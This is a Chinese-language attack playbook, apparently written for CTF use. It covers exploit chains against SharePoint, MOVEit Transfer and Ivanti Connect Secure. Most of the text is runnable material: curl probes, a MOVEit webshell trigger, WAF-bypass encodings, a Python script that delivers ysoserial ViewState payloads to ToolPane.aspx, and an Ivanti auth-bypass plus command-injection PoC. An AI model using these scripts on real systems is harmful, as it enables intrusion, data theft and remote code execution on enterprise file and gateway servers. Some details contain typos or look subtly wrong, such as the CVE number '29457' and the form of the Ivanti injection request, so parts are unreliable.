---
title: SharePoint、MOVEit 与 Ivanti 网关的未授权链、反序列化与版本判定
categories: ["web"]
topics: ["sharepoint", "moveit", "ivanti", "deserialization", "cve-2023-34362"]
signals: ["MicrosoftSharePointTeamServices", "/_layouts/15/ToolPane.aspx", "/human.aspx", "/api/v1/totp/user-backup-code", "X-Atlassian-Token"]
load_when: 目标是 SharePoint / MOVEit Transfer / Ivanti Connect Secure 等企业文件与网关设备，需要先判版本再选未授权链时载入
---

> **适用版本**：SharePoint 2013/2016/2019/SE、MOVEit Transfer 2021–2024、Ivanti Connect Secure 9.x/22.x
> **最后更新**：2026-12-06
> **覆盖**：SharePoint 29357+24955 组合链与 ToolPane 反序列化、MOVEit 34362/5806、Ivanti 46805+21887 与 2025-0282 的判读顺序
> **参考**：见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：这类设备几乎都把版本号写在响应头或静态资源里——SharePoint 有 `MicrosoftSharePointTeamServices: 16.0.0.10399`，MOVEit 登录页带 `MOVEit Transfer` 与构建号，Ivanti 的登录页 `/dana-na/auth/url_default/welcome.cgi` 会返回 `DSID` cookie。**先取版本，再决定打哪条链**，因为同一台设备上「未授权读写 / 认证绕过 / 反序列化」是三条互不通用的路。

```bash
# 1) SharePoint 版本：优先看响应头，其次 vti_bin
curl -sI http://TARGET/ | grep -iE 'MicrosoftSharePointTeamServices|X-SharePointHealthScore|SPRequestGuid'
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/_vti_bin/sites.asmx
curl -s -o /dev/null -w '%{http_code}\n' 'http://TARGET/_layouts/15/ToolPane.aspx'
# 2) SharePoint 匿名 API 面（29357 的前置观察点）
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/_api/web
curl -s -o /dev/null -w '%{http_code}\n' 'http://TARGET/_api/web/currentuser'
# 3) MOVEit 指纹：登录页 + human.aspx
curl -s http://TARGET/human.aspx | grep -oiE 'MOVEit[^<]{0,40}|version[^<]{0,20}' | head
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/machine.aspx
# 4) Ivanti 指纹：登录页与 DSID
curl -sI https://TARGET/dana-na/auth/url_default/welcome.cgi | grep -iE 'DSID|Set-Cookie|Server'
curl -sk https://TARGET/dana-na/nc/nc_gina_ver.txt -o /dev/null -w '%{http_code}\n'
# 5) Ivanti 46805 认证绕过（只读，取一个受保护接口的状态码）
curl -sk -o /dev/null -w '%{http_code}\n' \
  'https://TARGET/api/v1/totp/user-backup-code/../../system/maintenance/archiving/cloud-server-test-connection'
# 6) MOVEit SFTP 模块是否可达（5806 的前置）
timeout 5 bash -c 'echo | openssl s_client -connect TARGET:22 -quiet 2>/dev/null' | head -3
```

| 现象 | 推断 |
| --- | --- |
| `MicrosoftSharePointTeamServices: 16.0.0.103xx` | 2019 版；`< 16.0.10399.20005` 命中 CVE-2023-29357，`< 16.0.10398.20000` 命中 24955 |
| `/_api/web` 匿名 200 且返回 `d/__metadata` | 匿名 API 开着；直接读 `web/title`、`web/webs` 做资产测绘 |
| `/_layouts/15/ToolPane.aspx` 匿名 200 | ToolPane 反序列化面可达（31181/24955 链的落点） |
| `/human.aspx` 返回 MOVEit 登录页 | MOVEit Transfer；看 `machine.aspx` 与 `silverlight` 路径确认版本线 |
| `/api/v1/totp/user-backup-code/../../...` 返回 200 而非 302 | CVE-2023-46805 认证绕过成立，可继续打 21887 命令注入 |
| 22 端口是 MOVEit 的 SFTP 而非 OpenSSH | 2024-5806 的前置面存在（SFTP 模块启用） |
| 登录页 footer 版本与响应头不一致 | 反代/集群多节点，按响应头为准，并重复请求确认节点 |

## 核心知识点

### SharePoint：29357 是「钥匙」，24955 是「门」

CVE-2023-29357（认证绕过/EoP）：SharePoint Server 2019 < 16.0.10399.20005，CVSS 9.8，CWE-303。机制是访问令牌校验不严（`PR:N`），攻击者可以凭伪造/重放的身份调用 `_api` 并**被当作站点所有者**。单独利用只能拿到「以高权身份读 API」，不能直接执行代码。

CVE-2023-24955（代码注入/RCE）：SharePoint 2016 < 16.0.5395.1000、2019 < 16.0.10398.20000、Subscription Edition < 16.0.16130.20420，CVSS 7.2 且 `PR:H`（**必须是站点所有者**），CWE-94。它本身是「已认证漏洞」，这正是两者组合的原因：

```text
29357（无认证 → 站点所有者身份） + 24955（站点所有者 → 代码执行） = 未授权 RCE
```

判读顺序很重要：看到 24955 的 `PR:H` 不要直接放弃，先看 29357 是否在同一台机子上可用。两个都在 CISA KEV（分别 2024-01-10 与 2024-03-26）。

### SharePoint：ToolPane 与「不安全控件 + ViewState」

`/_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx` 是 Web Part 编辑页，它接受 `MSOTlPn_DWP` 参数并交给 `SafeControls` 白名单之外的控件做 ViewState 反序列化。CVE-2021-31181（2016 < 16.0.5161.1000、2019 < 16.0.10374.20000、Foundation 2013 SP1 < 15.0.5345.1000，CVSS 8.8，`PR:L`）就是这条路的公开化；在 24955 的链里，拿到站点所有者后可借该端点投递 `Microsoft.PerformancePoint.Scorecards` 系列类型的序列化负载，落地 webshell 或直接执行。

```text
POST /_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx
Content-Type: application/x-www-form-urlencoded
   MSOTlPn_DWP=<WebPart 定义 XML，含 __WebPartId / 序列化对象>
   __VIEWSTATE=<ysoserial.net 生成的 ViewState>
```

要点是**先有站点所有者才能过 `SafeControls` 的授权判定**，所以这条链在 CTF 里通常和 29357 一起出现；参数名与小版本相关，具体偏移与 gadget 需实测（`ysoserial.net -g TypeConfuseDelegate -f LosFormatter`）。

### MOVEit Transfer：CVE-2023-34362 的 SQLi → webshell

受影响 <2021.0.6(13.0.6) / 2021.1.4(13.1.4) / 2022.0.4(14.0.4) / 2022.1.5(14.1.5) / 2023.0.1(15.0.1)（含更早 unsupported 版本）；修复 2021.0.7 / 2021.1.5 / 2022.0.5 / 2022.1.6 / 2023.0.2。CVSS 9.8，CWE-89，**未授权**，CISA KEV 2023-06-02，2023 年 5–6 月被 Clop 大规模利用。

机制：`/human.aspx` 的 `language` 参数被拼进 SQL（会话/语言查询），可 UNION 注入写文件或操纵会话表；公开链的落点是**在实例的 web 目录写一个 `.aspx` webshell**（Mandiant 命名 LEMURLOOT，文件名为 `human2.aspx`，辅助文件 `App_Web_*.Copy.dll`）。原始 SQLi payload 依赖会话状态（先取 `ASP.NET_SessionId` 与 `token`）且随版本漂移，**逐字 payload 需实测**；

```text
POST /human.aspx?language=<injection>   HTTP/1.1
Cookie: ASP.NET_SessionId=<sid>
-> 后续: GET /human2.aspx?cmd=<base64 命令>    （webshell 约定参数名随家族变）
```

防御/取证线索：`human2.aspx`、`*.Copy.dll`、`machine.aspx` 的可疑 POST、以及 `MOVEit` 数据库里异常的 `language` 记录。

### MOVEit Transfer：CVE-2024-5806（SFTP 认证绕过）

受影响 2023.0.0–<2023.0.11、2023.1.0–<2023.1.6、2024.0.0–<2024.0.2；CVSS 9.1（厂商）/9.8（NVD），CWE-287。机制在 **SFTP 模块**：认证流程对用户/主机密钥的处理不当，使攻击者能以**任意已知用户名**登录 SFTP（不需要口令），随后写文件到用户目录——而 MOVEit 的 web 面会解析部分目录（`Human.aspx` 的上传目录），从而把「写文件」升级为「web 执行」。前提：SFTP 端口对外，且知道一个有效用户名（`/human.aspx` 的错误提示可枚举）。

### Ivanti Connect Secure：46805 + 21887 是组合，0282 是另一条

`web-pulse-secure.md` 已把 Ivanti/Pulse 的 `/dana-na/` 生态讲全，这里只补判读顺序与 2025 年的新链。

- **CVE-2023-46805**（认证绕过，ICS 9.x/22.x ≤9.1R18、≤22.6R2，CVSS 8.2，CWE-287，KEV 2024-01-10）：URL 编码的路径穿越 `%2e%2e%2f` 让 Flask 路由把请求当成「受保护」接口之外的路由，从而跳过认证。
- **CVE-2024-21887**（命令注入）：仅在通过 46805 拿到「已认证」视角后可用的管理接口里，参数被拼进系统命令。

公开链的形态：

```text
GET /api/v1/totp/user-backup-code/../../system/maintenance/archiving/cloud-server-test-connection
     -> 200（该接口受认证保护，200 即证明认证被绕过）
POST 同一路径（带 JSON: {"command":"..."}）-> 命令执行结果
```

- **CVE-2025-0282**（栈溢出预认证 RCE）：Connect Secure 22.7R2 ≤ v ≤ 22.7R2.4（修复 22.7R2.5）、Policy Secure 22.7R1 ≤ v ≤ 22.7R1.2、Neurons for ZTA ≤ 22.7R2.3；CWE-121/787，CVSS 9.0，KEV 2025-01-08。它不依赖 46805，是独立的内存破坏链，利用需要精确的版本匹配与堆布局，watchTowr 有过完整 walkthrough、Rapid7 有可编译 PoC（`sfewer-r7/CVE-2025-0282`）。CTF 里若给的是 22.7R2 系列，优先考虑这条；给 9.1R18 及更早，优先 46805。

### 三条路的选择逻辑

判版本 → 看「认证前能做什么」→ 再选：

| 目标 | 无认证可达 | 主链 |
| --- | --- | --- |
| SharePoint 2019 | `_api`/`_layouts` | 29357 拿站点所有者 → 24955/ToolPane 反序列化 |
| MOVEit | `/human.aspx`、`/machine.aspx` | 34362 SQLi 写 aspx；或 5806 SFTP 写文件 |
| Ivanti ICS | `/dana-na/auth/...`、`/api/v1/...` | 46805 绕认证 → 21887 注入；22.7R2 走 0282 |

## 攻击链与解题流程

### Step 1 版本钉死

**目的**：把「哪条链可用」从猜测变成表查询。

**命令**

```bash
curl -sI http://TARGET/ | grep -i 'MicrosoftSharePointTeamServices'
curl -s http://TARGET/human.aspx | grep -oiE 'MOVEit[^<]{0,40}'
curl -sk https://TARGET/dana-na/nc/nc_gina_ver.txt | head -c 200; echo
```

**失败分支**：响应头被反代剥掉时，SharePoint 用 `/_layouts/15/init.js` 里的 `_spPageContextInfo` 与 `MicrosoftSharePointTeamServices` 版本注释取版本；Ivanti 用 `/dana-na/psychic_html_glob/` 静态资源时间戳辅助。

### Step 2 SharePoint：确认匿名 API 面

**目的**：29357 的可利用性取决于能否在无凭据下调用站点 API。

**命令**

```bash
curl -s 'http://TARGET/_api/web?$select=Title,Url' | head -c 400; echo
curl -s -o /dev/null -w '%{http_code}\n' 'http://TARGET/_api/web/currentuser'
curl -s -o /dev/null -w '%{http_code}\n' 'http://TARGET/_api/web/lists'
```

**失败分支**：`_api` 返回 401 且带 `WWW-Authenticate: NTLM` 说明是认证站点；29357 的价值就在于伪造 token 绕过这一步，若拿不到有效 token 则退回「找泄露的 `FedAuth`/`rtFa` cookie」。

### Step 3 SharePoint：以站点所有者身份落地

**目的**：把 29357 的「高权身份」变成可用的持久会话或直接执行。

**命令**

```bash
# 伪造/重放 token 后以站点所有者视角读站点与列表
curl -s -H "Authorization: Bearer <token>" 'http://TARGET/_api/web?$select=Title'
# ToolPane 反序列化落点（需站点所有者，payload 用 ysoserial.net 生成）
curl -s -o /dev/null -w '%{http_code}\n' \
  'http://TARGET/_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx'
# 检查是否已有可写文档库（用于投放 aspx）
curl -s -H "Authorization: Bearer <token>" \
  'http://TARGET/_api/web/lists?$filter=BaseTemplate%20eq%20101&$select=Title,RootFolder/ServerRelativeUrl'
```

**失败分支**：ToolPane 返回 `Access Denied` 说明 SafeControls 判定没过，身份不是站点所有者；`_api` 读列表 403 但读 `web` 200 说明只是匿名权限，29457 的链需换更低权路径（如分享链接/`SharingLinks`）。

### Step 4 MOVEit：34362 的 SQLi 探测

**目的**：在不破坏数据的前提下确认 `language` 参数可控。

**命令**

```bash
curl -s -c mv.txt http://TARGET/human.aspx -o dev/null
SID=$(grep ASP.NET_SessionId mv.txt | awk '{print $7}')
curl -s -b mv.txt -X POST "http://TARGET/human.aspx" \
  --data-urlencode "language=en'" -o /dev/null -w '%{http_code}\n'
curl -s -b mv.txt -X POST "http://TARGET/human.aspx" \
  --data-urlencode "language=en" -o /dev/null -w '%{http_code}\n'
```

**失败分支**：`en'` 与 `en` 返回码一致说明参数已参数化（≥修复版本）；返回 500 且错误页泄露 SQL 说明可注入但需构造闭合；会话失效时一切返回登录页，先重新取 `ASP.NET_SessionId` 与 `token` 字段。

### Step 5 MOVEit：写文件 → web 执行

**目的**：SQLi 不能直接回显时，走「写 aspx 到 web 目录」的公开链。

**命令**

```bash
# 公开链的落地检查（家族约定文件）
for f in human2.aspx App_Web_human2.aspx human3.aspx; do
  curl -s -o /dev/null -w "$f -> %{http_code}\n" "http://TARGET/$f"; done
# 触发 webshell（参数名随家族变化，常见 cmd / c / Command）
curl -s "http://TARGET/human2.aspx?cmd=$(printf 'whoami' | base64 -w0)"
```

**失败分支**：`.aspx` 返回 404 且 SQLi 确认可注入，说明 web 目录不可写 → 改走数据库写文件到 `wwwroot` 之外再借 `MOVEit` 的「文件上传解析」；返回 200 但空体，检查是否需要 `Cookie` 里的 `token`。

### Step 6 Ivanti：46805 绕认证 → 21887 注入

**目的**：用一条 GET 证明绕过，再用一条 POST 拿执行，步骤最少。

**命令**

```bash
curl -sk -o /dev/null -w '%{http_code}\n' \
  'https://TARGET/api/v1/totp/user-backup-code/../../system/maintenance/archiving/cloud-server-test-connection'
curl -sk -X POST \
  'https://TARGET/api/v1/totp/user-backup-code/../../system/maintenance/archiving/cloud-server-test-connection' \
  -H 'Content-Type: application/json' \
  -d '{"command":"id; uname -a"}'
```

**失败分支**：返回 `302` 到 `/dana-na/auth/url_default/welcome.cgi` 说明已修（≥22.7R2.5 / 9.1R18.x 补丁）；返回 400 说明路径穿越被规范化，试双重编码 `%252e%252e%252f`；返回 200 但无命令回显时改把输出写到 `/data/runtime/...` 再从 `/dana-na/` 可取路径读回。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| SharePoint token 来自泄露 cookie | 抓到 `FedAuth`/`rtFa` | 直接重放，注意 `SPOIDCRL` 与时钟偏移 |
| SharePoint 站点不允许 aspx 上传 | 文档库禁止可执行 | 走 `_layouts` 已存在页面的参数注入，或 `SitePages` 里嵌入 Web Part |
| MOVEit 34362 payload 版本漂移 | SQL 结构随构建号变 | 用会话表枚举（`SELECT` 回显 session）先确认列数再 UNION |
| MOVEit 5806 用户名未知 | SFTP 需要有效用户名 | `/human.aspx` 错误提示与 `machine.aspx` 枚举；或从泄露的用户列表取 |
| MOVEit 移除 SFTP 模块 | 22 端口不通 | 5806 不可用，改打 34362 或 web 面的认证问题 |
| Ivanti 路径穿越被 WAF | 400/403 且响应含 WAF 页 | `%2e%2e%2f` → `%252e%252e%252f`，或 `..;/` 语义变体 |
| Ivanti 有客户端完整性检查器 | 请求被强制跳 `/dana-na/auth/url_default/welcome.cgi` | 先过 `Host Checker` 的 UA/Cookie 约定，再发利用请求 |
| SharePoint 多节点 | 一节点已修一节点未修 | 用 `Set-Cookie` 里的节点标识或 `SPRequestGuid` 区分，逐个打 |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| `curl` | ≥7.86 | 全部探测 | 穿越用 `--path-as-is`，否则 `../` 被客户端吃掉 |
| `ysoserial.net` | ≥1.36 | ViewState / LosFormatter gadget | SharePoint 链要用 `-f LosFormatter` 且对齐目标 .NET 版本 |
| `nmap` + `nse` | ≥7.94 | 22/443/8443 的模块识别 | MOVEit 的 SFTP banner 与 OpenSSH 不同 |
| `impacket` | ≥0.11 | SharePoint NTLM 认证与中继 | `ntlmrelayx` 在 29357 场景可用于横向 |
| `python3` + `requests` | ≥3.9 / ≥2.28 | 批量探测与 PoC 适配 | 路径穿越必须 `PreparedRequest` 手拼或 `--path-as-is` 等价 |

```bash
#!/usr/bin/env bash
# enterprise_edge_triage.sh —— SharePoint / MOVEit / Ivanti 只读分诊  用法: ./enterprise_edge_triage.sh https://target
B=${1%/}
curl -sI "$B/" | grep -iE 'MicrosoftSharePointTeamServices|SPRequestGuid' || echo "无 SharePoint 头"
curl -s -o /dev/null -w 'sp _api/web : %{http_code}\n' "$B/_api/web"
curl -s -o /dev/null -w 'sp ToolPane : %{http_code}\n' "$B/_layouts/15/ToolPane.aspx"
curl -s "$B/human.aspx" | grep -oiE 'MOVEit[^<]{0,40}' | head -1   # MOVEit 指纹
curl -s -o /dev/null -w 'mv machine  : %{http_code}\n' "$B/machine.aspx"
curl -sk -o /dev/null -w 'iv welcome  : %{http_code}\n' "$B/dana-na/auth/url_default/welcome.cgi"
curl -sk -o /dev/null -w 'iv 46805    : %{http_code}\n' \
  "$B/api/v1/totp/user-backup-code/../../system/maintenance/archiving/cloud-server-test-connection"
```

```python
#!/usr/bin/env python3
# toolpane_viewstate.py —— SharePoint ToolPane/ViewState 反序列化投递（需站点所有者）
# 用法: python3 toolpane_viewstate.py http://target payload.bin [FedAuth]
import sys, requests
BASE = sys.argv[1].rstrip("/")
PAYLOAD = open(sys.argv[2], "rb").read()
H = {"Content-Type": "application/x-www-form-urlencoded"}
if len(sys.argv) > 3:
    H["Cookie"] = f"FedAuth={sys.argv[3]}"
url = f"{BASE}/_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx"
r = requests.post(url, headers=H, timeout=20, verify=False,
                  data={"MSOTlPn_DWP": "", "__VIEWSTATE": PAYLOAD})
print("[*] status:", r.status_code, "len:", len(r.content))
# 200 + 无 "Access Denied" 说明通过了 SafeControls 判定；执行结果通常在侧信道（DNS/HTTP 回连）
if b"Access Denied" in r.content:
    print("[-] 身份不是站点所有者，先完成 29357 或拿到 FedAuth")
```

```python
#!/usr/bin/env python3
# ivanti_46805.py —— ICS 认证绕过 + 21887 命令注入（单发验证）
# 用法: python3 ivanti_46805.py https://target 'id'
import sys, json, requests, urllib3
urllib3.disable_warnings()
BASE, CMD = sys.argv[1].rstrip("/"), (sys.argv[2] if len(sys.argv) > 2 else "id")
PATH = ("/api/v1/totp/user-backup-code/../../system/maintenance/"
        "archiving/cloud-server-test-connection")
s = requests.Session()
g = s.get(BASE + PATH, verify=False, timeout=20, allow_redirects=False)
print("[1] 绕过探测:", g.status_code, "(200=绕过成立, 302=已修)")
if g.status_code != 200:
    sys.exit("[-] CVE-2023-46805 不可用")
p = s.post(BASE + PATH, verify=False, timeout=20, allow_redirects=False,
           headers={"Content-Type": "application/json"},
           data=json.dumps({"command": CMD}))
print("[2] 注入:", p.status_code)
print(p.text[:800])
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 24955 当未授权 | 403/`Access Denied` | 24955 是 `PR:H`，必须配 29357 或已有站点所有者 |
| 用 `curl` 打 Ivanti 穿越 | 302 到登录页，误判已修 | `curl --path-as-is` 或 `requests` 手拼 URL；客户端会规范化 `../` |
| 只看 footer 版本 | 判错分支 | SharePoint 用 `MicrosoftSharePointTeamServices` 头；MOVEit 用构建号；Ivanti 用 `nc_gina_ver.txt` |
| MOVEit 会话过期 | SQLi 全部返回登录页 | 每次请求前重新 `GET /human.aspx` 取 `ASP.NET_SessionId` 与 `token` |
| 直接请求 webshell 不生效 | 404/空 200 | 家族参数名不同（`cmd`/`c`），且可能需要特定 UA 或 Cookie |
| SharePoint 上传 aspx 被拦 | 文档库 403 | 走 `_layouts` 或 `SiteAssets`，或改用 Web Part 注入 |
| 忽视 KEV 时间 | 拿新链打旧实例 | 29357/24955 的补丁落在 2023-06 至 2024-03，按版本表筛 |
| Ivanti 只打了 0282 | 22.7R2.4 上崩溃无回显 | 0282 需精确堆布局与 PoC 适配，CTF 里通常有提示；否则回 46805 |
| 把 MOVEit 当纯 web | 漏掉 22 端口 | 5806 的前提是 SFTP 模块，`nmap -p22` 先看 banner |

## 进阶方向

- SharePoint 的 `SharingLinks`/`SharingEmail` 匿名分享链接是另一条免认证面，常绕过 `_api` 的 401。
- MOVEit 的「文件上传 → 解析执行」不只 web 目录：`MOVEit` 的 `Audit`/`Reports` 目录也会被服务解析，落点选择比 payload 更重要。
- Ivanti 的 `Host Checker` 与 `DSID` 会话绑定，可在拿到任意低权会话后尝试 `session fixation` 提权（历史 CVE-2019-11510 那套）。
- 企业边缘设备的取证痕迹：MOVEit 的 `machine.aspx` 日志、SharePoint 的 `ULS` 日志、Ivanti 的 `/data/` 与 `/home/` 下的脚本残骸。
- 与 `knowledge/web-pulse-secure.md` 联动：`/dana-na/` 生态的凭据泄露与 `DSID` 伪造，别在两张卡里重复造轮子。

## 参考来源

- NVD：CVE-2023-29357（SharePoint 认证绕过/EoP，2019 < 16.0.10399.20005，CVSS 9.8）：<https://nvd.nist.gov/vuln/detail/CVE-2023-29357>（访问于 2026-12-06）
- NVD：CVE-2023-24955（SharePoint RCE，2016/2019/SE 三个分支的构建号阈值，`PR:H`）：<https://nvd.nist.gov/vuln/detail/CVE-2023-24955>（访问于 2026-12-06）
- Microsoft MSRC 更新指南：CVE-2023-24955（官方受影响构建列表与补丁）：<https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-24955>（访问于 2026-12-06）
- NVD：CVE-2021-31181（SharePoint「不安全控件 + ViewState」RCE，ToolPane 线）：<https://nvd.nist.gov/vuln/detail/CVE-2021-31181>（访问于 2026-12-06）
- ZDI-21-573（CVE-2021-31181 的第三方分析，含控件与 ViewState 路径）：<https://www.zerodayinitiative.com/advisories/ZDI-21-573/>（访问于 2026-12-06）
- NVD：CVE-2023-34362（MOVEit Transfer `human.aspx` SQLi，2021.0.6/2022.0.4/2023.0.1 及更早）：<https://nvd.nist.gov/vuln/detail/CVE-2023-34362>（访问于 2026-12-06）
- NVD：CVE-2024-5806（MOVEit SFTP 认证绕过，2023.0.x/2023.1.x/2024.0.x）：<https://nvd.nist.gov/vuln/detail/CVE-2024-5806>（访问于 2026-12-06）
- NVD：CVE-2023-46805（Ivanti ICS 认证绕过，9.x/22.x ≤9.1R18、≤22.6R2）：<https://nvd.nist.gov/vuln/detail/CVE-2023-46805>（访问于 2026-12-06）
- NVD：CVE-2025-0282（Ivanti ICS 栈溢出预认证 RCE，22.7R2 ≤ v ≤ 22.7R2.4）：<https://nvd.nist.gov/vuln/detail/CVE-2025-0282>（访问于 2026-12-06）
